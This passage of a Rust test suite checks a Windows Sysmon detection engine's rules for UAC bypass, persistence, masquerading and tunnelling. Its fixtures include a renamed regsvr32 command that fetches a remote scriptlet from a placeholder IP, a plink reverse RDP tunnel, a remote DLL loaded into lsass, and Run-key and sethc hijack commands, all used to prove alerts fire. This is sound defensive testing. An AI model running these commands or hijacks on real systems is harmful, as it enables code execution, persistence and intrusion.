            "Microsoft-Windows-Application-Experience/Program-Telemetry",
            "Microsoft-Windows-Application-Experience",
            &[
                ("ExePath", "C:\\Program Files\\App\\app.exe"),
                ("FixName", "WinXPSP3"),
            ],
        );
        assert!(run(&ordinary_shim).is_empty());
        let tunnel = other(
            4624,
            "Security",
            "Microsoft-Windows-Security-Auditing",
            &[
                ("LogonType", "10"),
                ("IpAddress", "127.0.0.1"),
                ("TargetUserName", "IEUser"),
            ],
        );
        assert!(run(&tunnel).iter().any(|f| f.severity == Severity::High));
    }

    #[test]
    fn vendor_updater_requires_directory_boundary_and_installer_name() {
        let file = "C:\\Program Files\\Vendor\\1.0\\core.dll";
        let write = |process: &str| ev(11, &[("Image", process), ("TargetFilename", file)]);
        let high = |process: &str| run(&write(process)).iter().any(|f| f.rule_id == "WIN-SYS-MODULE-032" && f.severity == Severity::High);
        let signed = |process: &str, company: &str, status: &str| ev(11, &[("Image", process), ("TargetFilename", file), ("Signed", "true"), ("SignatureStatus", status), ("Company", company), ("Signer", company)]);
        let signed_high = |process: &str, company: &str, status: &str| run(&signed(process, company, status)).iter().any(|f| f.rule_id == "WIN-SYS-MODULE-032" && f.severity == Severity::High);
        let updater = "C:\\Users\\a\\AppData\\Local\\Temp\\Vendor\\setup.exe";
        assert!(!signed_high(updater, "Vendor Inc.", "Valid"));
        assert!(!signed_high("C:\\Windows\\Temp\\Vendor Autoupdate\\installing\\installer.exe", "Vendor", "Valid"));
        assert!(signed_high(updater, "VendorFake", "Valid"));
        assert!(signed_high(updater, "Other", "Valid"));
        assert!(signed_high(updater, "Vendor", "Invalid"));
        assert!(signed_high("C:\\Users\\a\\AppData\\Local\\Temp\\Other\\setup.exe", "Vendor", "Valid"));
        assert!(high(updater));
        assert!(high("C:\\Windows\\Temp\\Vendor Autoupdate\\installing\\installer.exe"));
        assert!(high("C:\\Users\\a\\AppData\\Local\\Temp\\Other\\setup.exe"));
        assert!(high("C:\\Users\\a\\AppData\\Local\\Temp\\Vendor\\installer.exe"));
        assert!(high("C:\\Users\\a\\AppData\\Local\\Temp\\Vendor\\msiexec.exe"));
        assert!(high("C:\\Program Files\\Other\\msiexec.exe"));
        assert!(high("C:\\Program Files\\Other\\setup.exe"));
        assert!(high("C:\\Users\\a\\AppData\\Local\\Temp\\Windows\\System32\\msiexec.exe"));
        assert!(!high("C:\\Windows\\System32\\msiexec.exe"));
        for (company, signer, publisher) in [("Vendor", "Other", "Vendor"), ("Other", "Vendor", "Vendor"), ("Vendor", "Vendor", "Other"), ("Vendor", "", ""), ("Vendor", "?", ""), ("Vendor", " - ", ""), ("Vendor", "", "?")] {
            let event = ev(11, &[("Image", updater), ("TargetFilename", file), ("Signed", "true"), ("SignatureStatus", "Valid"), ("Company", company), ("Signer", signer), ("Publisher", publisher)]);
            assert!(run(&event).iter().any(|f| f.rule_id == "WIN-SYS-MODULE-032" && f.severity == Severity::High), "{company}/{signer}/{publisher}");
        }
        assert!(!high("C:\\Windows\\servicing\\TrustedInstaller.exe"));
        for process in [
            "C:\\Users\\a\\AppData\\Local\\Temp\\evil-vendor.exe",
            "C:\\Users\\a\\AppData\\Local\\Temp\\vendor-installer.exe",
            "C:\\Users\\a\\AppData\\Local\\Temp\\VendorFake\\installer.exe",
            "C:\\Users\\a\\AppData\\Local\\Temp\\Vendor\\evil.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ] {
            assert!(high(process), "{process}");
        }
        assert!(high("C:\\Users\\a\\AppData\\Local\\Temp\\Other\\installer.exe"));
    }

    #[test]
    fn planted_system_module_and_print_port_dll_fire_but_signed_system_module_does_not() {
        let planted = ev(
            7,
            &[
                ("Image", "C:\\Windows\\System32\\wermgr.exe"),
                ("ImageLoaded", "C:\\Windows\\System32\\phoneinfo.dll"),
                ("Company", "?"),
                ("Signed", "false"),
            ],
        );
        assert!(run(&planted)
            .iter()
            .any(|f| f.rule_id == "WIN-SYS-MODULE-032"));
        let signed = ev(
            7,
            &[
                ("Image", "C:\\Windows\\System32\\wermgr.exe"),
                ("ImageLoaded", "C:\\Windows\\System32\\kernel32.dll"),
                ("Company", "Microsoft Corporation"),
                ("Signed", "true"),
            ],
        );
        assert!(run(&signed).is_empty());
        let port = ev(
            13,
            &[
                ("Image", "C:\\Windows\\System32\\spoolsv.exe"),
                ("TargetObject", "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Ports\\c:\\blah\\phoneinfo.dll"),
                ("Details", "(Empty)"),
            ],
        );
        assert!(run(&port).iter().any(|f| f.severity == Severity::High));
    }

    #[test]
    fn same_program_matches_launcher_and_64_bit_twin_only() {
        assert!(same_program("c:\\t\\procmon.exe", "c:\\t\\procmon64.exe"));
        assert!(!same_program("c:\\t\\a.exe", "c:\\t\\b.exe"));
    }

    #[test]
    fn auto_elevate_parent_spawning_shell_is_uac_bypass() {
        let e = ev(
            1,
            &[
                ("Image", "C:\\Windows\\System32\\cmd.exe"),
                ("ParentImage", "C:\\Windows\\System32\\fodhelper.exe"),
                ("CommandLine", "cmd.exe"),
            ],
        );
        assert!(run(&e).iter().any(|f| f.rule_id == "WIN-SYS-UAC-026"));
    }

    #[test]
    fn ordinary_shell_under_explorer_is_silent() {
        let e = ev(
            1,
            &[
                ("Image", "C:\\Windows\\System32\\cmd.exe"),
                ("ParentImage", "C:\\Windows\\explorer.exe"),
                ("CommandLine", "cmd.exe /c dir"),
            ],
        );
        assert!(run(&e).is_empty());
    }

    #[test]
    fn encoded_flag_accepts_any_prefix_but_not_execution_policy() {
        assert!(has_encoded_flag("powershell -nop -e aaaa"));
        assert!(has_encoded_flag("powershell -enc aaaa"));
        assert!(has_encoded_flag("powershell -encodedcommand aaaa"));
        assert!(!has_encoded_flag(
            "powershell -executionpolicy bypass -file x.ps1"
        ));
    }

    #[test]
    fn discord_reg_autorun_is_silent_but_other_run_payloads_remain_high() {
        let reg = |cmd: &str| {
            ev(1, &[("Image", "C:\\Windows\\System32\\reg.exe"), ("CommandLine", cmd)])
        };
        let benign = r#"reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Discord /d "C:\Users\User\AppData\Local\Discord\Update.exe --processStart Discord.exe" /f"#;
        assert!(!run(&reg(benign)).iter().any(|f| f.rule_id == "WIN-SYS-PERSIST-027"));
        let spaced = r#"reg.exe add HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run /v Discord /d "C:\Users\A B\AppData\Local\Discord\Update.exe" --processStart Discord.exe /f"#;
        assert!(!run(&reg(spaced)).iter().any(|f| f.rule_id == "WIN-SYS-PERSIST-027"));
        for cmd in [
            r#"reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Discord /d "C:\Users\User\AppData\Local\Discord\Update.exe --processStart evil.exe" /f"#,
            r#"reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Discord /d "C:\Users\User\AppData\Local\Temp\evil.exe" /f"#,
            r#"reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Security /d "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" /f"#,
            r#"reg.exe add HKCU\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe /v Discord /d "C:\Users\User\AppData\Local\Discord\Update.exe --processStart Discord.exe" /f"#,
        ] {
            assert!(run(&reg(cmd)).iter().any(|f| f.rule_id == "WIN-SYS-PERSIST-027" && f.severity == Severity::High), "{cmd}");
        }
    }

    #[test]
    fn spooler_builtin_monitor_key_creation_is_silent_but_value_and_other_writers_are_high() {
        let key = "HKLM\\System\\CurrentControlSet\\Control\\Print\\Monitors\\Microsoft Shared Fax Monitor";
        let reg = |id, image: &str, target: &str, event: &str| ev(id, &[("Image", image), ("TargetObject", target), ("EventType", event)]);
        let spool = "C:\\Windows\\System32\\spoolsv.exe";
        assert!(!run(&reg(12, spool, key, "CreateKey")).iter().any(|f| f.rule_id == "WIN-SYS-PERSIST-027"));
        assert!(run(&reg(13, spool, key, "SetValue")).iter().any(|f| f.rule_id == "WIN-SYS-PERSIST-027" && f.severity == Severity::High));
        assert!(run(&reg(12, "C:\\Users\\a\\AppData\\Local\\Temp\\spoolsv.exe", key, "CreateKey")).iter().any(|f| f.rule_id == "WIN-SYS-PERSIST-027"));
        assert!(run(&reg(12, spool, "HKLM\\System\\CurrentControlSet\\Control\\Print\\Monitors\\Evil", "CreateKey")).iter().any(|f| f.rule_id == "WIN-SYS-PERSIST-027"));
    }

    #[test]
    fn installer_writing_run_key_is_not_flagged_but_user_hijack_is() {
        let hijack = ev(
            13,
            &[
                (
                    "TargetObject",
                    "HKU\\S-1\\Software\\Classes\\ms-settings\\shell\\open\\command\\(Default)",
                ),
                ("Image", "C:\\Users\\a\\Downloads\\x.exe"),
                ("Details", "cmd.exe"),
            ],
        );
        assert!(run(&hijack).iter().any(|f| f.rule_id == "WIN-SYS-UAC-026"));
        let installer = ev(
            13,
            &[
                (
                    "TargetObject",
                    "HKU\\S-1\\Software\\Classes\\ms-settings\\shell\\open\\command\\(Default)",
                ),
                ("Image", "C:\\Windows\\System32\\msiexec.exe"),
            ],
        );
        assert!(run(&installer).is_empty());
    }

    #[test]
    fn signed_driver_from_system_path_is_silent_unsigned_is_flagged() {
        let ok = ev(
            6,
            &[
                ("ImageLoaded", "C:\\Windows\\System32\\drivers\\ok.sys"),
                ("Signed", "true"),
                ("SignatureStatus", "Valid"),
            ],
        );
        assert!(run(&ok).is_empty());
        let bad = ev(
            6,
            &[
                ("ImageLoaded", "C:\\Windows\\System32\\drivers\\evil.sys"),
                ("Signed", "false"),
                ("SignatureStatus", "Unavailable"),
            ],
        );
        assert!(run(&bad).iter().any(|f| f.rule_id == "WIN-SYS-MODULE-032"));
    }

    #[test]
    fn endpoint_tracking_cap_warns_once_and_keeps_existing_guid() {
        let mut state = EndpointState::default();
        for n in 0..MAX_TRACKED_PROCESSES { state.processes.insert(format!("guid{n}"), (String::new(), String::new())); }
        let e = ev(1, &[("Image", "C:\\Windows\\System32\\cmd.exe"), ("ProcessGuid", "new-guid")]);
        let mut out = Vec::new(); evaluate(&mut state, &e, 1, &mut out);
        assert!(out.iter().any(|h| h.rule_id == "WIN-SYS-COVERAGE-034"));
        out.clear(); evaluate(&mut state, &e, 1, &mut out); assert!(out.is_empty());
        let e = ev(1, &[("Image", "C:\\Windows\\System32\\cmd.exe"), ("ProcessGuid", "guid0"), ("IntegrityLevel", "High")]);
        evaluate(&mut state, &e, 1, &mut out);
        assert_eq!(state.processes.get("guid0").map(|v| v.0.as_str()), Some("high"));
    }

    #[test]
    fn tunnel_remote_module_and_masquerade_signals_fire_but_lookalikes_do_not() {
        for (path, expected) in [
            ("C:\\Windows\\System32\\svchost.exe", false),
            ("C:\\Users\\operator\\AppData\\Local\\Temp\\Windows\\System32\\svchost.exe", true),
            ("C:\\Program Files\\Other\\svchost.exe", true),
        ] {
            let event = ev(1, &[("Image", path), ("ParentImage", "C:\\Windows\\explorer.exe"), ("CommandLine", "svchost.exe")]);
            assert_eq!(run(&event).iter().any(|f| f.rule_id == "WIN-SYS-EXEC-025"), expected, "{path}");
        }
        let tunnel = ev(
            1,
            &[
                ("Image", "C:\\Users\\a\\Desktop\\plink.exe"),
                ("ParentImage", "C:\\Windows\\System32\\cmd.exe"),
                (
                    "CommandLine",
                    "plink.exe 10.0.2.18 -P 80 -R 127.0.0.3:4444:127.0.0.2:3389 -l test",
                ),
            ],
        );
        assert!(run(&tunnel)
            .iter()
            .any(|f| f.rule_id == "WIN-SYS-LATERAL-031"));
        let plain_ssh = ev(
            1,
            &[
                ("Image", "C:\\Windows\\System32\\OpenSSH\\ssh.exe"),
                ("ParentImage", "C:\\Windows\\System32\\cmd.exe"),
                ("CommandLine", "ssh.exe -l admin 10.0.0.5"),
            ],
        );
        assert!(run(&plain_ssh).is_empty());

        let remote_module = ev(
            7,
            &[
                ("Image", "C:\\Windows\\System32\\lsass.exe"),
                ("ImageLoaded", "\\\\172.16.0.9\\share\\lsadb.dll"),
                ("Signed", "false"),
            ],
        );
        assert!(run(&remote_module)
            .iter()
            .any(|f| f.severity == Severity::Critical));

        let copied_calc = ev(
            1,
            &[
                ("Image", "C:\\Users\\a\\AppData\\Local\\Temp\\word\\x.exe"),
                ("ParentImage", "C:\\Windows\\System32\\cmd.exe"),
                ("CommandLine", "x.exe"),
                ("Description", "Windows Calculator"),
                ("Company", "Microsoft Corporation"),
            ],
        );
        assert!(run(&copied_calc)
            .iter()
            .any(|f| f.rule_id == "WIN-SYS-EXEC-025"));
        let real_calc = ev(
            1,
            &[
                ("Image", "C:\\Windows\\System32\\calc.exe"),
                ("ParentImage", "C:\\Windows\\explorer.exe"),
                ("CommandLine", "calc.exe"),
                ("Description", "Windows Calculator"),
                ("Company", "Microsoft Corporation"),
            ],
        );
        assert!(run(&real_calc).is_empty());
    }

    #[test]
    fn trusted_writer_is_not_trusted_when_the_value_is_a_remote_or_shell_path() {
        let remote = ev(
            13,
            &[
                ("Image", "C:\\Windows\\System32\\svchost.exe"),
                (
                    "TargetObject",
                    "HKLM\\System\\CurrentControlSet\\Services\\NTDS\\DirectoryServiceExtPt",
                ),
                ("Details", "\\\\172.16.0.9\\share\\lsadb.dll"),
            ],
        );
        assert!(run(&remote)
            .iter()
            .any(|f| f.rule_id == "WIN-SYS-PERSIST-027"));
    }

    #[test]
    fn private_destination_from_proxy_binary_is_silent() {
        let e = ev(
            3,
            &[
                ("Image", "C:\\Windows\\System32\\rundll32.exe"),
                ("DestinationIp", "10.0.0.5"),
                ("Initiated", "true"),
            ],
        );
        assert!(run(&e).is_empty());
        let public = ev(
            3,
            &[
                ("Image", "C:\\Windows\\System32\\rundll32.exe"),
                ("DestinationIp", "203.0.113.7"),
                ("Initiated", "true"),
            ],
        );
        assert!(run(&public).iter().any(|f| f.rule_id == "WIN-SYS-NET-033"));
    }

    fn benign_events() -> Vec<OnPremEvent> {
        vec![
            ev(
                1,
                &[
                    ("Image", "C:\\Windows\\System32\\cmd.exe"),
                    ("ParentImage", "C:\\Windows\\explorer.exe"),
                    ("CommandLine", "\"C:\\Windows\\system32\\cmd.exe\""),
                    ("OriginalFileName", "Cmd.Exe"),
                ],
            ),
            ev(
                1,
                &[
                    ("Image", "C:\\Windows\\System32\\cmd.exe"),
                    ("ParentImage", "C:\\Windows\\System32\\svchost.exe"),
                    ("CommandLine", "cmd.exe /c C:\\Scripts\\backup.cmd"),
                ],
            ),
            ev(
                1,
                &[
                    ("Image", "C:\\Windows\\System32\\svchost.exe"),
                    ("ParentImage", "C:\\Windows\\System32\\services.exe"),
                    (
                        "CommandLine",
                        "C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule",
                    ),
                ],
            ),
            ev(
                1,
                &[
                    ("Image", "C:\\Windows\\System32\\msiexec.exe"),
                    ("ParentImage", "C:\\Windows\\explorer.exe"),
                    (
                        "CommandLine",
                        "msiexec.exe /i C:\\Installers\\agent.msi /qn",
                    ),
                ],
            ),
            ev(
                13,
                &[
                    (
                        "TargetObject",
                        "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
                    ),
                    ("Image", "C:\\Windows\\System32\\msiexec.exe"),
                    ("Details", "C:\\Program Files\\Vendor\\updater.exe"),
                ],
            ),
            ev(
                13,
                &[
                    (
                        "TargetObject",
                        "HKLM\\SYSTEM\\CurrentControlSet\\Services\\Spooler\\ImagePath",
                    ),
                    ("Image", "C:\\Windows\\System32\\services.exe"),
                    ("Details", "C:\\Windows\\System32\\spoolsv.exe"),
                ],
            ),
            ev(
                7,
                &[
                    ("Image", "C:\\Program Files\\Vendor\\app.exe"),
                    ("ImageLoaded", "C:\\Program Files\\Vendor\\helper.dll"),
                    ("Signed", "true"),
                    ("SignatureStatus", "Valid"),
                ],
            ),
            ev(
                11,
                &[
                    ("Image", "C:\\Windows\\System32\\svchost.exe"),
                    (
                        "TargetFilename",
                        "C:\\Windows\\System32\\Tasks\\Microsoft\\Windows\\Maintenance\\Idle",
                    ),
                ],
            ),
            ev(
                22,
                &[
                    (
                        "Image",
                        "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                    ),
                    ("QueryName", "pastebin.com"),
                ],
            ),
            ev(
                3,
                &[
                    ("Image", "C:\\Windows\\System32\\svchost.exe"),
                    ("DestinationIp", "203.0.113.9"),
                    ("DestinationPort", "443"),
                    ("Initiated", "true"),
                ],
            ),
            ev(
                10,
                &[
                    (
                        "SourceImage",
                        "C:\\Program Files\\Windows Defender\\MsMpEng.exe",
                    ),
                    ("TargetImage", "C:\\Windows\\system32\\lsass.exe"),
                    ("GrantedAccess", "0x1010"),
                ],
            ),
        ]
    }

    #[test]
    fn routine_administration_and_servicing_events_stay_silent() {
        let mut state = EndpointState::default();
        for e in benign_events() {
            let mut out = Vec::new();
            evaluate(&mut state, &e, e.event_id.unwrap_or(0), &mut out);
            assert!(
                out.is_empty(),
                "benign event {:?} fired {:?}",
                e.event_id,
                out.iter().map(|f| f.rule_id.clone()).collect::<Vec<_>>()
            );
        }
    }

    #[test]
    fn integrity_jump_under_user_path_parent_is_flagged_but_explorer_parent_is_not() {
        let mut state = EndpointState::default();
        let mut parent = ev(
            1,
            &[
                ("Image", "C:\\Users\\a\\Desktop\\tool.exe"),
                ("ProcessGuid", "{p1}"),
                ("IntegrityLevel", "Medium"),
            ],
        );
        parent.timestamp_ms = 1_000;
        let mut child = ev(
            1,
            &[
                ("Image", "C:\\Windows\\System32\\mmc.exe"),
                ("ParentImage", "C:\\Users\\a\\Desktop\\tool.exe"),
                ("ProcessGuid", "{c1}"),
                ("ParentProcessGuid", "{p1}"),
                ("IntegrityLevel", "High"),
            ],
        );
        child.timestamp_ms = 2_000;
        let mut out = Vec::new();
        evaluate(&mut state, &parent, 1, &mut out);
        evaluate(&mut state, &child, 1, &mut out);
        assert!(out.iter().any(|f| f.rule_id == "WIN-SYS-UAC-026"));

        let mut state = EndpointState::default();
        let mut explorer = ev(
            1,
            &[
                ("Image", "C:\\Windows\\explorer.exe"),
                ("ProcessGuid", "{p2}"),
                ("IntegrityLevel", "Medium"),
            ],
        );
        explorer.timestamp_ms = 1_000;
        let mut admin = ev(
            1,
            &[
                ("Image", "C:\\Windows\\System32\\cmd.exe"),
                ("ParentImage", "C:\\Windows\\explorer.exe"),
                ("ProcessGuid", "{c2}"),
                ("ParentProcessGuid", "{p2}"),
                ("IntegrityLevel", "High"),
            ],
        );
        admin.timestamp_ms = 2_000;
        let mut out = Vec::new();
        evaluate(&mut state, &explorer, 1, &mut out);
        evaluate(&mut state, &admin, 1, &mut out);
        assert!(out.is_empty());
    }

    #[test]
    fn renamed_system_utility_is_flagged_by_original_file_name() {
        let e = ev(
            1,
            &[
                ("Image", "C:\\ProgramData\\jabber.exe"),
                ("ParentImage", "C:\\Windows\\System32\\cmd.exe"),
                (
                    "CommandLine",
                    "jabber.exe /u /s /i:http://198.51.100.1/x.sct scrobj.dll",
                ),
                ("OriginalFileName", "REGSVR32.EXE"),
            ],
        );
        let hits = run(&e);
        assert!(hits.iter().any(|f| f.rule_id == "WIN-SYS-EXEC-025"));
        assert!(hits.len() >= 2);
    }

    #[test]
    fn older_sysmon_without_original_file_name_uses_the_pe_description() {
        let renamed = ev(
            1,
            &[
                ("Image", "C:\\ProgramData\\jabber.exe"),
                ("ParentImage", "C:\\Windows\\System32\\cmd.exe"),
                (
                    "CommandLine",
                    "jabber.exe /u /s /i:http://198.51.100.1/x.sct scrobj.dll",
                ),
                ("Description", "Microsoft(C) Register Server"),
                ("Company", "Microsoft Corporation"),
            ],
        );
        assert!(run(&renamed)
            .iter()
            .any(|f| f.event_or_status.contains("different file name")));
        let genuine = ev(
            1,
            &[
                ("Image", "C:\\Windows\\System32\\regsvr32.exe"),
                ("ParentImage", "C:\\Windows\\explorer.exe"),
                ("CommandLine", "regsvr32.exe /s vendor.dll"),
                ("Description", "Microsoft(C) Register Server"),
                ("Company", "Microsoft Corporation"),
            ],
        );
        assert!(run(&genuine).is_empty());
        let ise = ev(
            1,
            &[
                (
                    "Image",
                    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell_ise.exe",
                ),
                ("ParentImage", "C:\\Windows\\explorer.exe"),
                ("CommandLine", "powershell_ise.exe"),
                ("Description", "Windows PowerShell ISE"),
                ("Company", "Microsoft Corporation"),
            ],
        );
        assert!(run(&ise).is_empty());
    }
}
